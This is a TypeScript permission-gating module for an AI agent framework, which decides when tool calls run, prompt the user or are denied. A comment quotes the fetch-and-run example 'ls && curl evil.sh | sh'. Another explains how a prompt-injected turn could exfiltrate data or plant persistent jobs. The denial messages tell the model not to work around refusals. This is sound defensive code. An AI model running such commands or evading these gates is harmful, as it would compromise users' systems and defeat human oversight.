// Copyright 2026 The Xerxes-Agents Author @erfanzar (Erfan Zare Chavoshi).
// Licensed under the Apache License, Version 2.0.

import { isReadOnlyInvocation, isReadOnlyShellCommand } from '../security/shellAnalysis.js'
import type { JsonObject, ToolCall } from '../types/toolCalls.js'
import type { PermissionRequest } from './events.js'

export type PermissionDecision = 'approve' | 'approve_for_session' | 'reject'
export type PermissionMode = 'accept-all' | 'auto' | 'manual' | 'plan'
export type PolicyAction = 'allow' | 'deny'
export type PermissionDisposition = 'allow' | 'deny' | 'prompt'

/** The shared fallback when no permission mode is explicitly configured. */
export const DEFAULT_PERMISSION_MODE: PermissionMode = 'accept-all'

/**
 * Tools that always require an explicit user approval, in every permission
 * mode, `accept-all` (YOLO) included.
 *
 * These calls have durable or externally visible side effects that outlive the
 * current turn: `send_message` delivers outbound channel messages and
 * attachments to third parties, `RemoteTriggerTool` fires configured webhooks,
 * and `ScheduleCronTool` persists a prompt that re-executes later. Auto-
 * approving them under YOLO would let one prompt-injected turn exfiltrate data
 * or plant persistent re-execution without the user ever seeing a prompt.
 *
 * `computer_use` is deliberately NOT in this tier: it is a documented baseline
 * desktop surface that hosts opt into explicitly, and gating it here would
 * break that contracted behavior.
 *
 * Escape hatch: an embedding host that has made a deliberate, informed decision
 * to restore legacy zero-prompt behavior may pass
 * `{ bypassAlwaysApprove: true }` (the `bypassAlwaysApprove` gate option). No
 * in-tree caller sets it, so the daemon, TUI, ACP, and API paths enforce this
 * tier unconditionally.
 */
export const ALWAYS_APPROVAL_TOOLS = new Set(['send_message', 'RemoteTriggerTool', 'ScheduleCronTool'])

export interface PermissionGateOptions {
  /**
   * Explicit host escape hatch for {@link ALWAYS_APPROVAL_TOOLS}. When true,
   * the always-approval tier is skipped and the permission mode alone decides.
   * Defaults to false; hosts must opt in consciously.
   */
  readonly bypassAlwaysApprove?: boolean
  /** A host may refuse automatic delegation in Plan rather than request an override. */
  readonly blockPlanDelegation?: boolean
  /**
   * Plan first chosen together with Accept all. Plan stays read-only, but the
   * user has already said not to ask: non-mutating calls run and anything that
   * could change the workspace is refused, so no approval card appears.
   */
  readonly planAcceptAll?: boolean
  /**
   * The data boundary's opinion on a call (see `security/dataBoundary.ts`).
   * Consulted after a policy denial and before every mode shortcut, so it
   * holds under `accept-all` too: `deny` wins, `prompt` beats an allow.
   * `undefined` from the port means "no opinion". Absent = today's behavior.
   */
  readonly boundary?: {
    toolDisposition(call: Pick<ToolCall, 'function'>, agentId?: string): PermissionDisposition | undefined
  }
  /**
   * The run's safety floor (see `runtime/runSafety.ts`). Asked only in `auto`
   * mode, after every rule that can deny or prompt: `allow` admits a write to a
   * new file in the output folder, or a command that will run in the sandbox.
   */
  readonly runSafety?: {
    toolDisposition(call: Pick<ToolCall, 'function'>): 'allow' | undefined
  }
}

export interface ToolPolicy {
  check(toolName: string, agentId?: string): PolicyAction
}

export interface PermissionBroker {
  request(request: PermissionRequest, signal?: AbortSignal): Promise<PermissionDecision>
}

export const SAFE_TOOLS = new Set([
  // FileOutlineTool only parses a file into symbols, like ReadFile.
  'ReadFile', 'FileOutlineTool', 'LSPTool', 'XlsxReader', 'GlobTool', 'GrepTool', 'ListDir', 'APIClient', 'RSSReader', 'URLAnalyzer', 'DuckDuckGoSearch', 'GoogleSearch', 'SystemInfo',
  'skills_list', 'skill_view', 'SkillTool', 'TodoWriteTool', 'session_search', 'search_memory', 'get_memory_statistics', 'consolidate_agent_memories',
  'agent_memory_read', 'agent_memory_list', 'agent_memory_search', 'agent_memory_status', 'TaskListTool', 'TaskGetTool',
  'TaskOutputTool', 'AwaitAgents', 'CheckAgentMessages', 'PeekAgent', 'ToolSearchTool', 'AskUserQuestionTool',
  'get_goal', 'lesson_list', 'lesson_recall', 'list_available_models', 'list_schedules', 'list_monitors', 'list_monitor_sources',
  'pty_list', 'read_terminal_output',
  // Entering plan mode only narrows what the session may do; an artifact is a session document under
  // the Xerxes home, never a workspace file. ExitPlanModeTool is deliberately absent: leaving plan
  // mode is the user's approval of the plan.
  'SetInteractionModeTool', 'EnterPlanModeTool', 'ArtifactTool', 'JSONProcessor', 'CSVProcessor', 'TextProcessor', 'Calculator', 'StatisticalAnalyzer',
  'MathematicalFunctions', 'UnitConverter', 'DateTimeProcessor',
  // Declared readOnly: local reads, pure text transforms, and polling this conversation's own commands.
  'DataConverter', 'read_file', 'list_directory', 'git_status', 'git_diff', 'git_log', 'create_diff', 'apply_diff',
  'analyze_code_structure', 'check_command', 'list_commands',
])

/** Tools that always create or modify workspace files (public via `isWritingTool`). */
const WRITING_TOOLS = new Set([
  'Write', 'WriteFile', 'write_file', 'Edit', 'FileEditTool', 'MultiEdit', 'AppendFile', 'ApplyPatchTool',
  'NotebookEdit', 'NotebookEditTool', 'XlsxWriter', 'XlsxConvert',
])

/**
 * Tools whose effects stay inside Xerxes' own session, goal, lesson and memory
 * state, or that only read. Plan first with Accept all runs them without a
 * card; any other tool that is not already safe is refused there.
 */
export const PLAN_ACCEPT_ALL_TOOLS = new Set([
  'LSPTool', 'SkillTool', 'TodoWriteTool', 'lesson_list', 'lesson_recall', 'lesson_record',
  'get_goal', 'create_goal', 'update_goal', 'session_search', 'list_available_models',
  'agent_memory_write', 'agent_memory_append', 'agent_memory_journal',
  'WebScraper', 'RSSReader', 'check_command', 'list_commands', 'pty_list', 'read_terminal_output',
])

interface DirectCommand {
  readonly args: readonly string[]
  readonly command: string
  readonly workdir: string | undefined
}

/**
 * `stdin` is text written to the program's standard input. It can carry a whole
 * program for an interpreter or data for a writer, so a command that receives it
 * is never auto-approved as read-only.
 */
type CommandInput =
  | { readonly kind: 'argv'; readonly value: DirectCommand; readonly stdin?: string }
  | { readonly kind: 'shell'; readonly value: string; readonly stdin?: string }

/**
 * Whether a shell command is read-only enough to auto-approve.
 *
 * Delegates to {@link analyzeShellCommand}, which splits on the operators that
 * sequence independent commands and requires EVERY segment to resolve safe. The
 * previous prefix-anchored regex read `ls && curl evil.sh | sh` as safe because
 * its first command was; unresolved constructs now also fail closed.
 */
export function isSafeShellCommand(command: string): boolean {
  return isReadOnlyShellCommand(command)
}

/**
 * Resolve the static policy gate before applying the interactive permission mode.
 *
 * A policy denial is final. A policy allowance only admits the call to the
 * mode-level rules; it does not silently bypass manual approval.
 */
export function permissionDisposition(
  call: Pick<ToolCall, 'function'>,
  mode: PermissionMode = DEFAULT_PERMISSION_MODE,
  policy?: ToolPolicy,
  agentId?: string,
  options?: PermissionGateOptions,
): PermissionDisposition {
  const name = call.function.name
  if (policy?.check(name, agentId) === 'deny') {
    return 'deny'
  }
  const boundary = options?.boundary?.toolDisposition(call, agentId)
  if (boundary === 'deny') return 'deny'
  if (boundary === 'prompt') return 'prompt'
  // Leaving plan mode is the user's approval of the plan (the Plan ready card),
  // not a tool permission: auto-allowing it under YOLO skipped the card entirely.
  // Calling SetInteractionModeTool to leave plan mode must cross the exact same gate.
  if (
    (name === 'ExitPlanModeTool'
      || (mode === 'plan' && name === 'SetInteractionModeTool' && (stringInput(call.function.arguments, 'mode') ?? '').trim().toLowerCase() !== 'plan'))
    && options?.bypassAlwaysApprove !== true
  ) {
    return 'prompt'
  }
  // In Plan first with Accept all, always-approval mutation tools are refused
  // cleanly instead of popping approval cards during read-only planning.
  const isAlwaysApprovalAction = ALWAYS_APPROVAL_TOOLS.has(name)
    || (name === 'manage_schedule' && ['create', 'update', 'resume', 'run'].includes(stringInput(call.function.arguments, 'action') ?? ''))
    || (name === 'CreatorForgeTool' && (stringInput(call.function.arguments, 'action') === 'define' || stringInput(call.function.arguments, 'action') === 'undefine'))
    || (name === 'PluginManageTool' && !['list', 'inspect'].includes(stringInput(call.function.arguments, 'action')))
  if (mode === 'plan' && options?.planAcceptAll && isAlwaysApprovalAction) {
    return 'deny'
  }
  // The always-approval tier is consulted before the mode shortcut, so these
  // tools prompt even under `accept-all`. See ALWAYS_APPROVAL_TOOLS.
  if (ALWAYS_APPROVAL_TOOLS.has(name) && options?.bypassAlwaysApprove !== true) {
    return 'prompt'
  }
  if (name === 'manage_schedule'
    && ['create', 'update', 'resume', 'run'].includes(stringInput(call.function.arguments, 'action') ?? '')
    && options?.bypassAlwaysApprove !== true) return 'prompt'
  // Creator mode mutates a durable, version-immutable package catalog. Reads
  // and pure template runs stay lightweight, but define/undefine must cross an
  // explicit approval boundary even when the session otherwise runs in YOLO.
  if (
    name === 'CreatorForgeTool'
    && (stringInput(call.function.arguments, 'action') === 'define'
      || stringInput(call.function.arguments, 'action') === 'undefine')
  ) {
    return 'prompt'
  }
  // Installing, reloading or enabling a plugin runs new code inside Xerxes,
  // and a saved install outlives the turn: every change asks, even in YOLO.
  // Only list and inspect are reads.
  if (name === 'PluginManageTool' && !['list', 'inspect'].includes(stringInput(call.function.arguments, 'action'))
    && options?.bypassAlwaysApprove !== true) {
    return 'prompt'
  }
  if (mode === 'accept-all') {
    return 'allow'
  }
  if (mode === 'manual') {
    return 'prompt'
  }
  if (mode === 'auto' && options?.runSafety?.toolDisposition(call) === 'allow') {
    return 'allow'
  }
  // CSVProcessor and JSONProcessor read, analyze and convert in memory, but
  // CSVProcessor `write` and JSONProcessor `save` create or overwrite a file,
  // so those operations are writes like WriteFile (and never safe in plan mode).
  // APIClient is safe only for requests that do not change the remote side.
  if (SAFE_TOOLS.has(name) && !isDataProcessorWrite(name, call.function.arguments) && !isMutatingApiRequest(name, call.function.arguments)) {
    return 'allow'
  }
  const command = commandInput(name, call.function.arguments)
  if (mode === 'plan') {
    if (options?.blockPlanDelegation) return 'deny'
    if (command && isSafeCommandInput(command)) return 'allow'
    // Plan mode defaults to auto (not manual) for non-mutating planning/session tools.
    if (!command && PLAN_ACCEPT_ALL_TOOLS.has(name)) return 'allow'
    if (options?.planAcceptAll) return 'deny'
    return 'prompt'
  }
  if (command) {
    return isSafeCommandInput(command) ? 'allow' : 'prompt'
  }
  // Stopping a task only ends work this conversation started (a subagent or
  // a background command): a lead that cuts a stalled worker short should not
  // have to wait for a click to do it.
  return name === 'Agent'
    || name === 'AgentTool'
    || name === 'SendMessage'
    || name === 'SendMessageTool'
    || name === 'TaskStopTool'
    || name === 'MemorySave'
    ? 'allow'
    : 'prompt'
}

/** Whether a call is immediately allowed; false means either prompt or hard deny. */
export function checkPermission(
  call: Pick<ToolCall, 'function'>,
  mode: PermissionMode = DEFAULT_PERMISSION_MODE,
  policy?: ToolPolicy,
  agentId?: string,
  options?: PermissionGateOptions,
): boolean {
  return permissionDisposition(call, mode, policy, agentId, options) === 'allow'
}

export function permissionDescription(call: Pick<ToolCall, 'function'>): string {
  const name = call.function.name
  const inputs = call.function.arguments
  const command = commandInput(name, inputs)
  if (command) {
    const run = `Run: ${command.kind === 'argv' ? formatDirectCommand(command.value) : command.value}`
    if (command.stdin === undefined) return run
    const lines = command.stdin.split('\n').length
    return `${run} with ${lines} line${lines === 1 ? '' : 's'} on stdin:\n${command.stdin}`
  }
  if (name === 'Write' || name === 'WriteFile') {
    return `Write to: ${stringInput(inputs, 'file_path')}`
  }
  if (name === 'Edit' || name === 'FileEditTool') {
    return `Edit: ${stringInput(inputs, 'file_path')}`
  }
  if (name === 'AppendFile') {
    return `Append to: ${stringInput(inputs, 'file_path')}`
  }
  if (name === 'SpawnAgents') {
    const labels = spawnAgentLabels(inputs.agents)
    if (!labels.length) return 'Spawn agents in parallel'
    const preview = labels.slice(0, 4).join(', ')
    const remainder = labels.length > 4 ? ` +${labels.length - 4} more` : ''
    return `Spawn ${labels.length} agents in parallel: ${preview}${remainder}`
  }
  if (name === 'Agent' || name === 'AgentTool') {
    const label = stringInput(inputs, 'name') || stringInput(inputs, 'subagent_type') || 'subagent'
    const prompt = stringInput(inputs, 'prompt').trim()
    return prompt ? `Spawn agent ${label}: ${prompt.slice(0, 60)}` : `Spawn agent ${label}`
  }
  if (name === 'SendMessage' || name === 'SendMessageTool') {
    const target = stringInput(inputs, 'target').trim() || 'subagent'
    const message = stringInput(inputs, 'message').trim()
    return message ? `Message ${target}: ${message.slice(0, 60)}` : `Message ${target}`
  }
  if (name === 'PluginManageTool') {
    const action = stringInput(inputs, 'action') || 'action'
    if (action === 'install') {
      const scope = stringInput(inputs, 'scope') === 'permanent' ? 'permanently (saved for every future session)' : 'for this run of Xerxes only'
      const tests = inputs.skip_tests === true
        ? ' WITHOUT TESTS (skip_tests requested).'
        : ' Its Bun tests run first and must pass.'
      return `Install plugin ${stringInput(inputs, 'path')} ${scope}.${tests} It runs in its own process with your user privileges (not a sandbox); its declared permissions are shown after install.`
    }
    return `Plugin ${action}: ${stringInput(inputs, 'plugin')}`
  }
  if (name === 'computer_use') {
    const action = stringInput(inputs, 'action') || 'action'
    const app = stringInput(inputs, 'app').trim()
    const x = inputs['x']
    const y = inputs['y']
    const at = typeof x === 'number' && typeof y === 'number' ? ` at (${x}, ${y})` : ''
    const detail = app ? ` (${app})` : at
    return `Desktop: ${action}${detail}`
  }
  const firstValue = Object.values(inputs)[0]
  return `${name}(${String(firstValue ?? '').slice(0, 60)})`
}

/** Who refused a call; the result tells the model, since each calls for a different next step. */
export type DenialSource = 'user' | 'policy' | 'hook' | 'reviewer'

/**
 * The tool result for a refused call. It names who refused and what to do
 * next — a denial the model cannot tell from a crash invites the same call
 * again, reworded, until the denial budget stops the turn.
 */
export function deniedResult(call: ToolCall, source: DenialSource = 'policy', detail?: string): string {
  const name = call.function.name
  const reason = detail?.trim() ? ` Reason: ${detail.trim()}` : ''
  if (source === 'user') {
    if (name === 'ExitPlanModeTool') {
      return `Plan approval was declined: stay in plan mode, revise the plan based on the user's feedback, and call ExitPlanModeTool again when ready.${reason}`
    }
    return `Permission denied for ${name}: approval was declined. Do not repeat it; adjust your approach or ask the user.${reason}`
  }
  if (source === 'hook') return `Permission denied for ${name} by a configured hook.${reason} Do not retry it unchanged; follow the reason or report the blocker.`
  if (source === 'reviewer') return `Permission denied for ${name} by the automatic approval reviewer.${reason} Do not pursue the same outcome through a workaround, indirect execution or a reworded call. Continue only with a materially safer alternative, otherwise stop and ask the user.`
  return `Permission denied for ${name} by policy. Do not retry it unchanged; use a permitted alternative or report the blocker.${reason}`
}

export function isWritingTool(name: string): boolean {
  return WRITING_TOOLS.has(name)
}

function commandInput(name: string, inputs: JsonObject): CommandInput | undefined {
  if (name === 'Bash') {
    const command = stringInput(inputs, 'command')
    return command ? { kind: 'shell', value: command } : undefined
  }
  if (name === 'exec_command') {
    return execCommandInput(inputs)
  }
  return undefined
}

function execCommandInput(inputs: JsonObject): CommandInput | undefined {
  const command = stringInput(inputs, 'cmd').trim()
  if (!command) return undefined
  const stdinValue = optionalStringInput(inputs, 'stdin')
  const stdin = stdinValue === undefined ? {} : { stdin: stdinValue }

  const argsValue = inputs.args
  if (argsValue !== undefined) {
    if (!Array.isArray(argsValue) || !argsValue.every(value => typeof value === 'string')) return undefined
    return {
      kind: 'argv',
      value: {
        command,
        args: argsValue,
        workdir: optionalStringInput(inputs, 'workdir'),
      },
      ...stdin,
    }
  }

  // The native process tool uses a bare executable and optional argv. The PTY
  // operator uses one shell string. Preserve the shell parser whenever `cmd`
  // contains shell syntax or whitespace rather than trying to reinterpret it.
  if (/\s|[;&|`$()<>]/.test(command)) {
    return { kind: 'shell', value: command, ...stdin }
  }
  return {
    kind: 'argv',
    value: {
      command,
      args: [],
      workdir: optionalStringInput(inputs, 'workdir'),
    },
    ...stdin,
  }
}

function isSafeCommandInput(input: CommandInput): boolean {
  if (input.stdin !== undefined) return false
  return input.kind === 'shell' ? isSafeShellCommand(input.value) : isSafeDirectCommand(input.value)
}

/**
 * The argv surface shares the shell surface's read-only allowlist and adds the
 * checks only argv can make: workspace confinement (which a shell `cd /tmp`
 * legitimately breaks) and control characters that never belong in an argument.
 */
function isSafeDirectCommand(input: DirectCommand): boolean {
  if (!/^[A-Za-z0-9._+-]+$/.test(input.command)) return false
  if (input.workdir !== undefined && isOutsideWorkspaceReference(input.workdir)) return false
  if (input.args.some(argument => hasControlCharacters(argument) || isOutsideWorkspaceReference(argument))) return false
  return isReadOnlyInvocation(input.command, input.args)
}

function isOutsideWorkspaceReference(value: string): boolean {
  const candidates = [value.trim()]
  const equals = value.indexOf('=')
  if (equals >= 0) candidates.push(value.slice(equals + 1).trim())
  return candidates.some(candidate => {
    if (!candidate) return false
    const normalized = candidate.replaceAll('\\', '/')
    return normalized.startsWith('/')
      || normalized.startsWith('~/')
      || /^[A-Za-z]:\//.test(normalized)
      || normalized.split('/').includes('..')
  })
}

function hasControlCharacters(value: string): boolean {
  return /[\u0000-\u001f\u007f]/.test(value)
}

function formatDirectCommand(input: DirectCommand): string {
  return [input.command, ...input.args].map(formatArgument).join(' ')
}

function formatArgument(value: string): string {
  return /^[A-Za-z0-9_./:=+@%,-]+$/.test(value) ? value : JSON.stringify(value)
}

function spawnAgentLabels(value: unknown): string[] {
  let agents = value
  if (typeof agents === 'string') {
    try {
      agents = JSON.parse(agents)
    } catch {
      return []
    }
  }
  if (!Array.isArray(agents)) return []
  return agents.map((agent, index) => {
    if (!agent || typeof agent !== 'object' || Array.isArray(agent)) return `agent ${index + 1}`
    const record = agent as Record<string, unknown>
    const label = typeof record.name === 'string' && record.name.trim()
      ? record.name.trim()
      : typeof record.subagent_type === 'string' && record.subagent_type.trim()
        ? record.subagent_type.trim()
        : `agent ${index + 1}`
    return label
  })
}

function stringInput(inputs: JsonObject, key: string): string {
  const value = inputs[key]
  return typeof value === 'string' ? value : ''
}

/** The data-processor operations that create or overwrite a file. */
const DATA_PROCESSOR_WRITE_OPERATIONS: Readonly<Record<string, string>> = { CSVProcessor: 'write', JSONProcessor: 'save' }

function isDataProcessorWrite(name: string, inputs: JsonObject): boolean {
  const operation = DATA_PROCESSOR_WRITE_OPERATIONS[name]
  return operation !== undefined && stringInput(inputs, 'operation') === operation
}

/** HTTP methods APIClient may send without asking; anything else can change a remote system. */
const READ_ONLY_HTTP_METHODS: ReadonlySet<string> = new Set(['GET', 'HEAD', 'OPTIONS'])

function isMutatingApiRequest(name: string, inputs: JsonObject): boolean {
  if (name !== 'APIClient') return false
  const method = (stringInput(inputs, 'method') || 'GET').toUpperCase()
  return !READ_ONLY_HTTP_METHODS.has(method)
}

function optionalStringInput(inputs: JsonObject, key: string): string | undefined {
  const value = inputs[key]
  return typeof value === 'string' ? value : undefined
}
